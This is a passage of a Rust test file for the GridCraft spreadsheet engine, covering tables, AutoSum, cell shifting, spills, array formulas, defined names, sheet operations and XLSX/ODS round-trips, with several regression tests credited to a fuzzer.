    s.execute("home.insertSheet", json!({"name": "Report"})).unwrap();
    s.execute(
        "range.setValues",
        json!({"range": "A1", "values": [["=SUM(Orders[Amount])"], ["=ROWS(Orders[Amount])"], ["=Orders[[#Totals],[Amount]]"]]}),
    )
    .unwrap();
    s.execute("sheet.activate", json!({"sheet": "Sheet1"})).unwrap();
    let report = |s: &mut Session| {
        let f = s.execute("sheet.read", json!({"sheet": "Report", "range": "A1:A3", "formulas": true})).unwrap().to_string();
        let d = s.doc().unwrap();
        let sh = d.wb.sheet(d.wb.sheet_index("Report").unwrap()).unwrap();
        (f, (0..3).map(|r| sh.value(CellRef::new(r, 0))).collect::<Vec<_>>())
    };
    let before = report(&mut s);
    assert!(before.0.contains("Orders[Amount]"), "{}", before.0);
    assert_eq!(before.1, [Value::Number(60.0), Value::Number(3.0), Value::Number(60.0)]);
    for rows in ["1:1", "1:2", "1:4"] {
        let e = s.execute("home.deleteRows", json!({"rows": rows})).unwrap_err();
        assert!(e.to_string().contains("shift cells in a table"), "{rows}: {e}");
    }
    let d = s.doc().unwrap();
    let t = &d.wb.active().unwrap().tables[0];
    assert_eq!(t.range.a1(), "A1:B5");
    let names: Vec<_> = t.columns.iter().map(|c| c.name.as_str()).collect();
    assert_eq!(names, ["Item", "Amount"]);
    assert_eq!(report(&mut s), before);
    // Deleting a record, or the whole table with its header, still works.
    s.execute("home.deleteRows", json!({"rows": "3:3"})).unwrap();
    assert_eq!(report(&mut s).1, [Value::Number(40.0), Value::Number(2.0), Value::Number(40.0)]);
    s.execute("home.deleteRows", json!({"rows": "1:4"})).unwrap();
    assert!(s.doc().unwrap().wb.active().unwrap().tables.is_empty());
}

#[test]
fn a_whole_column_table_without_headers_stays_on_the_sheet() {
    // Found by the command-sequence fuzzer: the inserted header row pushed the table's end past
    // the last row, so the table had an invalid range and was dropped from the XLSX file.
    let mut s = s();
    s.execute("insert.table", json!({"range": "A:C", "header": false})).unwrap();
    let d = s.doc().unwrap();
    assert_eq!(d.wb.sheet(0).unwrap().tables[0].range.a1(), "A:C");
    s.execute("cell.set", json!({"cell": "E1", "input": "=ROWS(Table1)"})).unwrap();
    assert_eq!(v(&s, "E1"), Value::Number(1_048_575.0));
    reopen(&mut s);
    assert_eq!(v(&s, "E1"), Value::Number(1_048_575.0));
    s.execute("cell.set", json!({"cell": "F1048576", "input": "x"})).unwrap();
    let e = s.execute("insert.table", json!({"range": "F:F", "header": false})).unwrap_err();
    assert!(e.to_string().contains("pushed off the end"), "{e}");
}

#[test]
fn inserting_a_column_next_to_far_right_data_names_gridcraft_in_the_refusal() {
    let mut sess = s();
    sess.execute("cell.set", json!({"cell": "XFD1", "input": "2"})).unwrap();
    let e = sess.execute("home.insertColumns", json!({"cols": "A:A"})).unwrap_err();
    assert!(e.to_string().contains("GridCraft cannot shift nonblank cells"), "{e}");
    assert!(!e.to_string().contains("Excel"), "{e}");
}

#[test]
fn inserting_cells_refuses_to_push_values_off_the_sheet() {
    for (shift, edge, last_fit, last_ok) in [("right", "XFD1", "XFC1", "XFD1"), ("down", "A1048576", "A1048575", "A1048576")] {
        let mut sess = s();
        sess.execute("cell.set", json!({"cell": "A1", "input": "1"})).unwrap();
        sess.execute("cell.set", json!({"cell": edge, "input": "2"})).unwrap();
        let e = sess.execute("home.insertCells", json!({"range": "A1", "shift": shift})).unwrap_err();
        assert!(e.to_string().contains("loss of data"), "{e}");
        assert!(e.to_string().contains("GridCraft") && !e.to_string().contains("Excel"), "{e}");
        assert_eq!(v(&sess, "A1"), Value::Number(1.0));
        assert_eq!(v(&sess, edge), Value::Number(2.0));
        // A value that still fits moves to the last valid cell.
        let mut sess = s();
        sess.execute("cell.set", json!({"cell": last_fit, "input": "2"})).unwrap();
        sess.execute("home.insertCells", json!({"range": "A1", "shift": shift})).unwrap();
        assert_eq!(v(&sess, last_ok), Value::Number(2.0));
    }
}

#[test]
fn autosum_over_whole_rows_is_one_undo_step_within_the_data() {
    // Found by the command-sequence fuzzer: AutoSum over rows `3:5` ran one `cell.set` per column
    // (16,384 undo steps, so undo never got back to the start).
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A3", "values": [[1, 2], [3, 4], [5, 6]]})).unwrap();
    s.execute("formulas.autoSum", json!({"range": "3:5"})).unwrap();
    assert_eq!(v(&s, "A6"), Value::Number(9.0));
    assert_eq!(v(&s, "B6"), Value::Number(12.0));
    let d = s.doc().unwrap();
    assert_eq!(d.undo.len(), 2);
    assert_eq!(d.wb.active().unwrap().cells.used_range().unwrap().a1(), "A3:B6");
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(v(&s, "A6"), Value::Empty);
    assert_eq!(v(&s, "B6"), Value::Empty);
}

fn formula_at(s: &Session, a: &str) -> Option<String> {
    s.doc().unwrap().wb.active().unwrap().cell(CellRef::parse(a).unwrap()).and_then(|c| c.formula.as_ref().map(|f| f.text.clone()))
}

#[test]
fn autosum_of_a_single_cell_stops_at_a_blank_cell() {
    // #3291: a blank row between two blocks of numbers ended the guess one block too late, so the
    // second total summed the first block (and its total) as well.
    let mut s = s();
    s.execute("range.setValues", json!({"range": "B4", "values": [[1], [2], [3]]})).unwrap();
    s.execute("cell.set", json!({"cell": "B7", "input": "=SUM(B4:B6)"})).unwrap();
    s.execute("range.setValues", json!({"range": "B9", "values": [[10], [20]]})).unwrap();
    s.execute("selection.set", json!({"cell": "B11"})).unwrap();
    s.execute("formulas.autoSum", json!({})).unwrap();
    assert_eq!(v(&s, "B11"), Value::Number(30.0));
}

#[test]
fn autosum_over_a_row_totals_it_to_the_right() {
    // As in Excel: a row selected and AutoSum puts one total to its right, not a one-cell total
    // under each of its cells.
    let mut s = s();
    s.execute("range.setValues", json!({"range": "B2", "values": [[1, 2, 3, 4]]})).unwrap();
    s.execute("formulas.autoSum", json!({"range": "B2:E2"})).unwrap();
    assert_eq!(formula_at(&s, "F2").as_deref(), Some("SUM(B2:E2)"));
    assert_eq!(v(&s, "F2"), Value::Number(10.0));
    assert!(gridcraft_core::RangeRef::parse("B3:F3").unwrap().iter().all(|c| v(&s, &c.a1()) == Value::Empty), "nothing under the row");
    assert_eq!(s.doc().unwrap().undo.len(), 2, "one undo step");
    // A row whose last cell is empty takes its total there.
    s.execute("range.setValues", json!({"range": "B4", "values": [[5, 6, 7]]})).unwrap();
    s.execute("formulas.autoSum", json!({"range": "B4:E4"})).unwrap();
    assert_eq!(formula_at(&s, "E4").as_deref(), Some("SUM(B4:D4)"));
    assert_eq!(v(&s, "F4"), Value::Empty);
    // AVERAGE and the rest go the same way.
    s.execute("formulas.autoSum", json!({"range": "B2:E2", "function": "average"})).unwrap();
    assert_eq!(formula_at(&s, "F2").as_deref(), Some("AVERAGE(B2:E2)"));
}

#[test]
fn autosum_over_a_whole_row_totals_it_after_the_data() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A2", "values": [[1, 2, 3]]})).unwrap();
    s.execute("formulas.autoSum", json!({"range": "2:2"})).unwrap();
    assert_eq!(formula_at(&s, "D2").as_deref(), Some("SUM(A2:C2)"));
    assert_eq!(s.doc().unwrap().wb.active().unwrap().cells.used_range().unwrap().a1(), "A2:D2", "not out to the last column");
}

#[test]
fn autosum_fills_a_selections_empty_last_column_and_row() {
    // As in Excel: an empty last column takes each row's total, an empty last row each column's,
    // and with both the corner takes the total of the block.
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[1, 2], [3, 4]]})).unwrap();
    s.execute("formulas.autoSum", json!({"range": "A1:C2"})).unwrap();
    assert_eq!((formula_at(&s, "C1").as_deref(), formula_at(&s, "C2").as_deref()), (Some("SUM(A1:B1)"), Some("SUM(A2:B2)")));
    assert_eq!((v(&s, "C1"), v(&s, "C2")), (Value::Number(3.0), Value::Number(7.0)));
    assert!(gridcraft_core::RangeRef::parse("A3:C3").unwrap().iter().all(|c| v(&s, &c.a1()) == Value::Empty), "no totals under the rows");

    s.execute("range.setValues", json!({"range": "E1", "values": [[1, 2], [3, 4]]})).unwrap();
    let steps = s.doc().unwrap().undo.len();
    s.execute("formulas.autoSum", json!({"range": "E1:G3"})).unwrap();
    for (cell, formula, value) in
        [("E3", "SUM(E1:E2)", 4.0), ("F3", "SUM(F1:F2)", 6.0), ("G1", "SUM(E1:F1)", 3.0), ("G2", "SUM(E2:F2)", 7.0), ("G3", "SUM(E1:F2)", 10.0)]
    {
        assert_eq!(formula_at(&s, cell).as_deref(), Some(formula), "{cell}");
        assert_eq!(v(&s, cell), Value::Number(value), "{cell}");
    }
    assert_eq!(s.doc().unwrap().undo.len(), steps + 1, "one undo step");

    // Neither empty: totals below each column, as before.
    s.execute("range.setValues", json!({"range": "I1", "values": [[1, 2], [3, 4]]})).unwrap();
    s.execute("formulas.autoSum", json!({"range": "I1:J2"})).unwrap();
    assert_eq!((formula_at(&s, "I3").as_deref(), formula_at(&s, "J3").as_deref()), (Some("SUM(I1:I2)"), Some("SUM(J1:J2)")));
    assert_eq!(v(&s, "K1"), Value::Empty);
}

#[test]
fn insert_and_delete_cells_never_shift_part_of_a_table() {
    // Found by the command-sequence fuzzer: Delete Cells moved part of a table's cells (so two
    // tables overlapped) or narrowed a table without dropping its columns, and a table without
    // headers pushed the cells of another table down from under it.
    let mut s = s();
    s.execute("range.setValues", json!({"range": "D8", "values": [["a", "b", "c"], [1, 2, 3], [4, 5, 6]]})).unwrap();
    s.execute("insert.table", json!({"range": "D8:F10", "header": true})).unwrap();
    for (cmd, range, shift) in [
        ("home.deleteCells", "E9:G9", "left"),
        ("home.deleteCells", "E9", "up"),
        ("home.insertCells", "C9:D9", "down"),
        ("home.deleteCells", "D8:F8", "up"),
        ("home.insertCells", "A9:B9", "right"),
    ] {
        let e = s.execute(cmd, json!({"range": range, "shift": shift})).unwrap_err();
        assert!(e.to_string().contains("shift cells in a table"), "{cmd} {range} {shift}: {e}");
    }
    // Whole table columns: the table loses (or gains) columns with them.
    s.execute("home.deleteCells", json!({"range": "E7:E12", "shift": "left"})).unwrap();
    let names = |s: &Session| -> Vec<String> { s.doc().unwrap().wb.sheet(0).unwrap().tables[0].columns.iter().map(|c| c.name.clone()).collect() };
    assert_eq!(names(&s), ["a", "c"]);
    assert_eq!(s.doc().unwrap().wb.sheet(0).unwrap().tables[0].range.a1(), "D8:E10");
    s.execute("home.insertCells", json!({"range": "E8:E10", "shift": "right"})).unwrap();
    assert_eq!(names(&s), ["a", "Column2", "c"]);
    assert_eq!(v(&s, "E8"), Value::text("Column2"));
    let e = s.execute("insert.table", json!({"range": "H1:H2", "name": "T1"})).unwrap_err();
    assert!(e.to_string().contains("not valid"), "a cell reference isn't a table name: {e}");
    let e = s.execute("insert.table", json!({"range": "D5:F6", "header": false})).unwrap_err();
    assert!(e.to_string().contains("shift cells in a table"), "{e}");
}

#[test]
fn table_names_with_a_hyphen_are_rejected() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Qty"], [7]]})).unwrap();
    let e = s.execute("insert.table", json!({"range": "A1:A2", "header": true, "name": "A-B"})).unwrap_err();
    assert!(e.to_string().contains("not valid"), "{e}");
    assert!(s.doc().unwrap().wb.table("A-B").is_none());
    s.execute("insert.table", json!({"range": "A1:A2", "header": true, "name": "Sales"})).unwrap();
    let e = s.execute("table.rename", json!({"table": "Sales", "name": "A-B"})).unwrap_err();
    assert!(e.to_string().contains("not valid"), "{e}");
    assert!(s.doc().unwrap().wb.table("Sales").is_some());
    assert!(s.execute("table.rename", json!({"table": "Sales", "name": ".AB"})).is_err());
    s.execute("table.rename", json!({"table": "Sales", "name": "A_B"})).unwrap();
    assert!(s.doc().unwrap().wb.table("A_B").is_some());
}

#[test]
fn undo_and_redo_keep_the_watch_window_list() {
    // Found by the command-sequence fuzzer: the list lives in the workbook but isn't an edit, so
    // undoing an earlier edit swapped in a snapshot without it.
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "1"})).unwrap();
    s.execute("formulas.watchWindow", json!({"add": "Sheet1!A1"})).unwrap();
    let watched = |s: &mut Session| -> Vec<String> {
        let rows = s.execute("formulas.watchWindow", json!({})).unwrap();
        rows.as_array().unwrap().iter().map(|r| r["cell"].as_str().unwrap().to_string()).collect()
    };
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(watched(&mut s), ["Sheet1!A1"], "kept after undo");
    s.execute("edit.redo", json!({})).unwrap();
    assert_eq!(watched(&mut s), ["Sheet1!A1"], "kept after redo");
}

#[test]
fn merging_over_a_spill_blocks_it_and_unmerging_unblocks_it() {
    // Found by the command-sequence fuzzer: merges changed no cell the spill depended on, so the
    // spill went on as if the merged cells were free (a full recalc gave #SPILL!).
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "=SEQUENCE(3)"})).unwrap();
    s.execute("home.mergeCenter", json!({"range": "A2:B3"})).unwrap();
    assert_eq!(v(&s, "A1"), Value::Error(gridcraft_core::CellError::Spill));
    s.execute("home.mergeCenter", json!({"range": "A2:B3"})).unwrap();
    assert_eq!(v(&s, "A1"), Value::Number(1.0));
    assert_eq!(v(&s, "A3"), Value::Number(3.0));
}

#[test]
fn inserting_a_link_without_text_preserves_a_spill_child() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "=SEQUENCE(3)"})).unwrap();
    assert_eq!(v(&s, "A2"), Value::Number(2.0));
    s.execute("insert.link", json!({"cell": "A2", "target": "https://example.org"})).unwrap();
    assert_eq!(v(&s, "A1"), Value::Number(1.0));
    assert_eq!(v(&s, "A2"), Value::Number(2.0));
    let d = s.doc().unwrap();
    let at = CellRef::parse("A2").unwrap();
    assert_eq!(d.wb.active().unwrap().hyperlinks.get(&at).map(|link| link.target.as_str()), Some("https://example.org"));
}

#[test]
fn inserting_a_link_without_text_preserves_an_empty_spill_child() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1:C3", "values": [["a", "x", 1], ["b", "x", 2], ["a", "y", 3]]})).unwrap();
    s.execute("cell.set", json!({"cell": "K1", "input": "=PIVOTBY(A1:A3,B1:B3,C1:C3,LAMBDA(x,SUM(x)))"})).unwrap();
    assert_eq!(v(&s, "K1"), Value::Empty);
    let at = CellRef::parse("M3").unwrap();
    assert_eq!(v(&s, "M3"), Value::Empty);
    assert_eq!(s.doc().unwrap().wb.active().unwrap().spill_anchor(at), Some(CellRef::parse("K1").unwrap()));
    s.execute("insert.link", json!({"cell": "M3", "target": "https://example.org"})).unwrap();
    assert_eq!(v(&s, "K1"), Value::Empty);
    assert_eq!(v(&s, "M3"), Value::Empty);
    let d = s.doc().unwrap();
    assert_eq!(d.wb.active().unwrap().hyperlinks.get(&at).map(|link| link.target.as_str()), Some("https://example.org"));
}

#[test]
fn multi_cell_array_formulas_and_tables_dont_overlap() {
    // Found by the command-sequence fuzzer: an array over a table header lost its value to the
    // header name written as text, then showed #SPILL! (and reloaded from XLSX differently).
    let mut s = s();
    s.execute("range.setValues", json!({"range": "B2", "values": [["Item", "Qty"], ["x", 2]]})).unwrap();
    s.execute("insert.table", json!({"range": "B2:C3", "header": true})).unwrap();
    s.execute("selection.set", json!({"range": "B1:B2"})).unwrap();
    let e = s.execute("cell.set", json!({"input": "=1", "array": true})).unwrap_err();
    assert!(e.to_string().contains("aren't allowed in tables"), "{e}");
    assert_eq!(v(&s, "B2"), Value::text("Item"));
    s.execute("selection.set", json!({"range": "E1:E2"})).unwrap();
    s.execute("cell.set", json!({"input": "=1", "array": true})).unwrap();
    let e = s.execute("insert.table", json!({"range": "E2:F3"})).unwrap_err();
    assert!(e.to_string().contains("aren't allowed in tables"), "{e}");
    // One-cell arrays are fine.
    s.execute("selection.set", json!({"range": "C3"})).unwrap();
    s.execute("cell.set", json!({"input": "=5", "array": true})).unwrap();
    assert_eq!(v(&s, "C3"), Value::Number(5.0));
}

#[test]
fn copies_of_a_long_named_sheet_get_unique_names() {
    // Found by the command-sequence fuzzer: `name (2)` was cut to 31 characters, so the second
    // copy of a 30-character name took the first copy's name.
    let mut s = s();
    s.execute("sheet.rename", json!({"sheet": 0, "name": "Long name of a sheet 31 chars!"})).unwrap();
    s.execute("sheet.move", json!({"sheet": 0, "to": 1, "copy": true})).unwrap();
    s.execute("sheet.move", json!({"sheet": 0, "to": 2, "copy": true})).unwrap();
    let d = s.doc().unwrap();
    let names: Vec<&str> = d.wb.sheets.iter().map(|x| x.name.as_str()).collect();
    assert_eq!(names, ["Long name of a sheet 31 chars!", "Long name of a sheet 31 cha (2)", "Long name of a sheet 31 cha (3)"]);
}

#[test]
fn row_and_column_inserts_move_legacy_array_ranges() {
    // Found by the command-sequence fuzzer: the formula cell moved but its array range stayed,
    // so the array covered the wrong cells (and read back from XLSX as #SPILL!).
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "7"})).unwrap();
    s.execute("selection.set", json!({"range": "C3:D3"})).unwrap();
    s.execute("cell.set", json!({"input": "=$A$1*2", "array": true})).unwrap();
    s.execute("home.insertColumns", json!({"cols": "B:B"})).unwrap();
    s.execute("home.insertRows", json!({"rows": "1:1"})).unwrap();
    let d = s.doc().unwrap();
    let f = d.wb.sheet(0).unwrap().cell(CellRef::new(3, 3)).and_then(|x| x.formula.clone()).unwrap();
    assert_eq!(f.array, Some(gridcraft_core::RangeRef::parse("D4:E4").unwrap()));
    assert_eq!(v(&s, "E4"), Value::Number(14.0));
    reopen(&mut s);
    assert_eq!(v(&s, "E4"), Value::Number(14.0));
}

#[test]
fn part_of_a_legacy_array_cant_be_changed() {
    // Found by the command-sequence fuzzer: a value typed into an array cell showed in the
    // workbook, but the file kept the array there (Excel refuses the edit).
    let mut s = s();
    s.execute("selection.set", json!({"range": "A1:A3"})).unwrap();
    s.execute("cell.set", json!({"input": "=5", "array": true})).unwrap();
    let e = s.execute("range.setValues", json!({"range": "A2", "values": [[13]]})).unwrap_err();
    assert!(e.to_string().contains("part of an array"), "{e}");
    assert_eq!(v(&s, "A2"), Value::Number(5.0));
    // Replacing the whole array is fine.
    s.execute("range.setValues", json!({"range": "A1", "values": [[1], [2], [3]]})).unwrap();
    assert_eq!(v(&s, "A2"), Value::Number(2.0));
}

#[test]
fn create_names_from_selection() {
    let names = |s: &Session| -> Vec<(String, String)> {
        let mut v: Vec<_> = s.doc().unwrap().wb.names.iter().map(|n| (n.name.clone(), n.formula.clone())).collect();
        v.sort();
        v
    };
    let named = |n: &str, f: &str| (n.to_string(), f.to_string());
    let mut s = s();
    s.execute(
        "range.setValues",
        json!({"range": "A1", "values": [["", "Jan", "Feb", ""], ["North", 1, 2, "N"], ["South", 3, 4, "S"], ["", "First", "Second", ""]]}),
    )
    .unwrap();
    s.execute("formulas.createFromSelection", json!({"range": "A1:D4", "top": false, "bottom": true, "right": true})).unwrap();
    assert_eq!(
        names(&s),
        [named("First", "Sheet1!$B$1:$B$3"), named("N", "Sheet1!$A$2:$C$2"), named("S", "Sheet1!$A$3:$C$3"), named("Second", "Sheet1!$C$1:$C$3")]
    );
    // Existing names are kept unless replacing is asked for.
    let r = s.execute("formulas.createFromSelection", json!({"range": "A1:C3", "top": true, "left": true})).unwrap();
    assert_eq!(r["created"], 4);
    let r = s.execute("formulas.createFromSelection", json!({"range": "B1:C3", "top": true})).unwrap();
    assert_eq!((r["created"].clone(), r["skipped"].clone()), (json!(0), json!(["Jan", "Feb"])));
    s.execute("cell.set", json!({"cell": "B1", "input": "N"})).unwrap();
    let r = s.execute("formulas.createFromSelection", json!({"range": "B1:B3", "replace": true})).unwrap();
    assert_eq!(r["created"], 1);
    assert!(names(&s).contains(&named("N", "Sheet1!$B$2:$B$3")));
    assert!(names(&s).contains(&named("North", "Sheet1!$B$2:$C$2")));
}

#[test]
fn names_that_look_like_references_are_refused() {
    let mut s = s();
    for bad in ["R1C1", "r2", "C3", "RC", "R", "c", "rc12", "A1", "XFD1048576", "1st"] {
        assert!(s.execute("formulas.defineName", json!({"name": bad, "refersTo": "=1"})).is_err(), "{bad}");
    }
    for good in ["R1C1X", "Rate", "RCx", "Rx", "_R1", "Cost"] {
        s.execute("formulas.defineName", json!({"name": good, "refersTo": "=1"})).unwrap();
    }
}

#[test]
fn lambda_names_keep_their_case_in_calls() {
    let mut s = s();
    s.execute("formulas.defineName", json!({"name": "Double", "refersTo": "=LAMBDA(x,x*2)"})).unwrap();
    s.execute("formulas.defineName", json!({"name": "Quad", "refersTo": "=LAMBDA(x,Double(Double(x)))"})).unwrap();
    s.execute("cell.set", json!({"cell": "A1", "input": "=double(4)+Quad(1)+sum(1)"})).unwrap();
    assert_eq!(s.execute("cell.get", json!({"cell": "A1"})).unwrap()["formula"], "=Double(4)+Quad(1)+SUM(1)");
    assert_eq!(v(&s, "A1"), Value::Number(13.0));
    let r = s.execute("file.saveBytes", json!({"format": "xlsx"})).unwrap();
    let b64 = r["base64"].as_str().unwrap().to_string();
    s.execute("file.open", json!({"name": "x.xlsx", "base64": b64})).unwrap();
    assert_eq!(s.execute("cell.get", json!({"cell": "A1"})).unwrap()["formula"], "=Double(4)+Quad(1)+SUM(1)");
    let quad = s.doc().unwrap().wb.names.iter().find(|n| n.name == "Quad").unwrap().formula.clone();
    assert_eq!(quad, "LAMBDA(x,Double(Double(x)))");
    assert_eq!(v(&s, "A1"), Value::Number(13.0));
}

#[test]
fn sheets() {
    let mut s = s();
    s.execute("home.insertSheet", json!({})).unwrap();
    s.execute("cell.set", json!({"cell": "A1", "input": "5"})).unwrap();
    s.execute("sheet.rename", json!({"name": "Data"})).unwrap();
    s.execute("sheet.activate", json!({"sheet": 0})).unwrap();
    s.execute("cell.set", json!({"cell": "A1", "input": "=Data!A1*2"})).unwrap();
    assert_eq!(v(&s, "A1"), Value::Number(10.0));
    s.execute("sheet.rename", json!({"sheet": "Data", "name": "My Data"})).unwrap();
    assert_eq!(s.execute("cell.get", json!({"cell": "A1"})).unwrap()["formula"], "='My Data'!A1*2");
}

#[test]
fn sheet_operations_keep_names_on_their_sheets() {
    let names = |s: &Session| -> Vec<(String, Option<String>, String)> {
        let wb = &s.doc().unwrap().wb;
        let mut v: Vec<_> =
            wb.names.iter().map(|n| (n.name.clone(), n.scope.and_then(|i| wb.sheet(i)).map(|s| s.name.clone()), n.formula.clone())).collect();
        v.sort();
        v
    };
    let named = |n: &str, scope: Option<&str>, f: &str| (n.to_string(), scope.map(str::to_string), f.to_string());
    let mut s = s();
    s.execute("home.insertSheet", json!({"name": "Data"})).unwrap();
    s.execute("home.insertSheet", json!({"name": "Notes"})).unwrap();
    s.execute("formulas.defineName", json!({"name": "Rate", "refersTo": "=Data!$A$1", "scope": "Data"})).unwrap();
    s.execute("formulas.defineName", json!({"name": "Rate", "refersTo": "=Notes!$B$1", "scope": "Notes"})).unwrap();
    s.execute("formulas.defineName", json!({"name": "Total", "refersTo": "=Data!$C$1"})).unwrap();
    // Moving Data (index 1) to the end: its names go with it.
    s.execute("sheet.move", json!({"sheet": "Data", "to": 2})).unwrap();
    assert_eq!(names(&s), [named("Rate", Some("Data"), "Data!$A$1"), named("Rate", Some("Notes"), "Notes!$B$1"), named("Total", None, "Data!$C$1")]);
    // Copying Data to the front copies its sheet-level names, referring to the copy.
    s.execute("sheet.move", json!({"sheet": "Data", "to": 0, "copy": true})).unwrap();
    assert_eq!(s.doc().unwrap().wb.sheets[0].name, "Data (2)");
    assert_eq!(
        names(&s),
        [
            named("Rate", Some("Data"), "Data!$A$1"),
            named("Rate", Some("Data (2)"), "'Data (2)'!$A$1"),
            named("Rate", Some("Notes"), "Notes!$B$1"),
            named("Total", None, "Data!$C$1")
        ]
    );
    // Deleting Data removes its names; names referring to it become #REF!.
    s.execute("home.deleteSheet", json!({"sheet": "Data"})).unwrap();
    assert_eq!(
        names(&s),
        [named("Rate", Some("Data (2)"), "'Data (2)'!$A$1"), named("Rate", Some("Notes"), "Notes!$B$1"), named("Total", None, "#REF!")]
    );
    // Deleting a name in one scope keeps the others.
    s.execute("formulas.deleteName", json!({"name": "rate", "scope": "Notes"})).unwrap();
    assert_eq!(names(&s), [named("Rate", Some("Data (2)"), "'Data (2)'!$A$1"), named("Total", None, "#REF!")]);
    assert!(s.execute("formulas.deleteName", json!({"name": "Total", "scope": "Notes"})).is_err());
    s.execute("formulas.deleteName", json!({"name": "Total", "scope": "Workbook"})).unwrap();
    assert_eq!(names(&s).len(), 1);
}

#[test]
fn deleting_a_3d_span_end_sheet_keeps_the_rest() {
    let book = || {
        let mut s = s();
        for name in ["Sheet2", "Sheet3", "Results"] {
            s.execute("home.insertSheet", json!({"name": name})).unwrap();
        }
        for (sheet, n) in [("Sheet1", 3), ("Sheet2", 5), ("Sheet3", 7)] {
            s.execute("sheet.activate", json!({"sheet": sheet})).unwrap();
            s.execute("cell.set", json!({"cell": "A1", "input": n.to_string()})).unwrap();
        }
        s.execute("sheet.activate", json!({"sheet": "Results"})).unwrap();
        s.execute("cell.set", json!({"cell": "A1", "input": "=SUM(Sheet1:Sheet3!A1)"})).unwrap();
        s.execute("cell.set", json!({"cell": "B1", "input": "=Sheet1!A1"})).unwrap();
        s
    };
    let gone = Value::Error(gridcraft_core::CellError::Ref);
    for (deleted, total, direct) in [("Sheet1", 12.0, gone), ("Sheet3", 8.0, Value::Number(3.0)), ("Sheet2", 10.0, Value::Number(3.0))] {
        let mut s = book();
        s.execute("home.deleteSheet", json!({"sheet": deleted})).unwrap();
        s.execute("sheet.activate", json!({"sheet": "Results"})).unwrap();
        assert_eq!(v(&s, "A1"), Value::Number(total), "deleting {deleted}");
        assert_eq!(v(&s, "B1"), direct, "deleting {deleted}");
    }
}

#[test]
fn workbook_view_roundtrips_after_sheet_deletion_and_reordering() {
    let view = gridcraft_model::WorkbookView { show_sheet_tabs: false, show_horizontal_scroll: true, show_vertical_scroll: false, tab_ratio: 350 };
    for (initial_active, command, params, expected_order, expected_active) in [
        ("Third", "home.deleteSheet", json!({"sheet": "First"}), vec!["Second", "Third"], 1),
        ("Third", "home.deleteSheet", json!({"sheet": "Third"}), vec!["First", "Second"], 1),
        ("First", "home.deleteSheet", json!({"sheet": "Third"}), vec!["First", "Second"], 0),
        ("Third", "sheet.move", json!({"sheet": "Third", "to": 0}), vec!["Third", "First", "Second"], 0),
        ("Third", "sheet.move", json!({"sheet": "First", "to": 2}), vec!["Second", "Third", "First"], 2),
    ] {
        let mut session = s();
        session.execute("sheet.rename", json!({"name": "First"})).unwrap();
        for name in ["Second", "Third"] {
            session.execute("home.insertSheet", json!({"name": name})).unwrap();
        }
        std::sync::Arc::make_mut(&mut session.doc_mut().unwrap().wb).view = view;
        session.execute("sheet.activate", json!({"sheet": initial_active})).unwrap();
        session.execute(command, params).unwrap();

        let wb = &session.doc().unwrap().wb;
        assert_eq!(wb.active_sheet(), expected_active, "{command}");
        assert_eq!(wb.sheets.iter().map(|s| s.name.as_str()).collect::<Vec<_>>(), expected_order, "{command}");
        let (back, _) = gridcraft_xlsx::read_xlsx(&gridcraft_xlsx::write_xlsx(wb).unwrap()).unwrap();
        assert_eq!(back.sheets.iter().map(|s| s.name.as_str()).collect::<Vec<_>>(), expected_order, "{command} after reopening");
        assert_eq!(back.active_sheet(), expected_active, "activeTab follows {command}");
        assert_eq!(back.active().unwrap().name, expected_order[expected_active], "the active sheet is not a stale index");
        assert_eq!(back.view, view, "workbook display settings survive {command}");
    }
}

#[test]
fn xlsx_roundtrip_through_engine() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["a", 1], ["b", 2]]})).unwrap();
    s.execute("cell.set", json!({"cell": "B3", "input": "=SUM(B1:B2)"})).unwrap();
    let r = s.execute("file.saveBytes", json!({"format": "xlsx"})).unwrap();
    let b64 = r["base64"].as_str().unwrap().to_string();
    s.execute("file.open", json!({"name": "x.xlsx", "base64": b64})).unwrap();
    assert_eq!(v(&s, "B3"), Value::Number(3.0));
}

fn ods_fixture() -> Vec<u8> {
    use std::io::{Cursor, Write};
    let mut zip = zip::ZipWriter::new(Cursor::new(Vec::new()));
    let options = zip::write::SimpleFileOptions::default().compression_method(zip::CompressionMethod::Stored);
    for (name, data) in [
        ("mimetype", "application/vnd.oasis.opendocument.spreadsheet"),
        (
            "META-INF/manifest.xml",
            r#"<manifest:manifest xmlns:manifest="urn:oasis:names:tc:opendocument:xmlns:manifest:1.0" manifest:version="1.3"><manifest:file-entry manifest:full-path="/" manifest:media-type="application/vnd.oasis.opendocument.spreadsheet"/><manifest:file-entry manifest:full-path="content.xml" manifest:media-type="text/xml"/></manifest:manifest>"#,
        ),
        (
            "content.xml",
            r#"<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" xmlns:table="urn:oasis:names:tc:opendocument:xmlns:table:1.0" xmlns:text="urn:oasis:names:tc:opendocument:xmlns:text:1.0" xmlns:of="urn:oasis:names:tc:opendocument:xmlns:of:1.2" office:version="1.3"><office:body><office:spreadsheet><table:table table:name="Data"><table:table-row><table:table-cell office:value-type="float" office:value="42" table:formula="of:=SUM([.B1:.B2])"/><table:table-cell office:value-type="string"><text:p>Original data</text:p></table:table-cell></table:table-row></table:table></office:spreadsheet></office:body></office:document-content>"#,
        ),
    ] {
        zip.start_file(name, options).unwrap();
        zip.write_all(data.as_bytes()).unwrap();
    }
    zip.finish().unwrap().into_inner()
}

#[test]
fn ods_import_keeps_cached_values_and_reports_limits() {
    let bytes = ods_fixture();
    assert_eq!(gridcraft_xlsx::sniff(&bytes), gridcraft_xlsx::Format::Ods);
    for name in ["source.ods", "source.xlsx"] {
        let mut s = s();
        let r = s.execute("file.open", json!({"name": name, "base64": crate::io::base64_encode(&bytes)})).unwrap();
        assert!(!r["warnings"].as_array().unwrap().is_empty());
        assert!(s.take_ui_requests().iter().any(|r| matches!(r, crate::UiRequest::Message(_))));
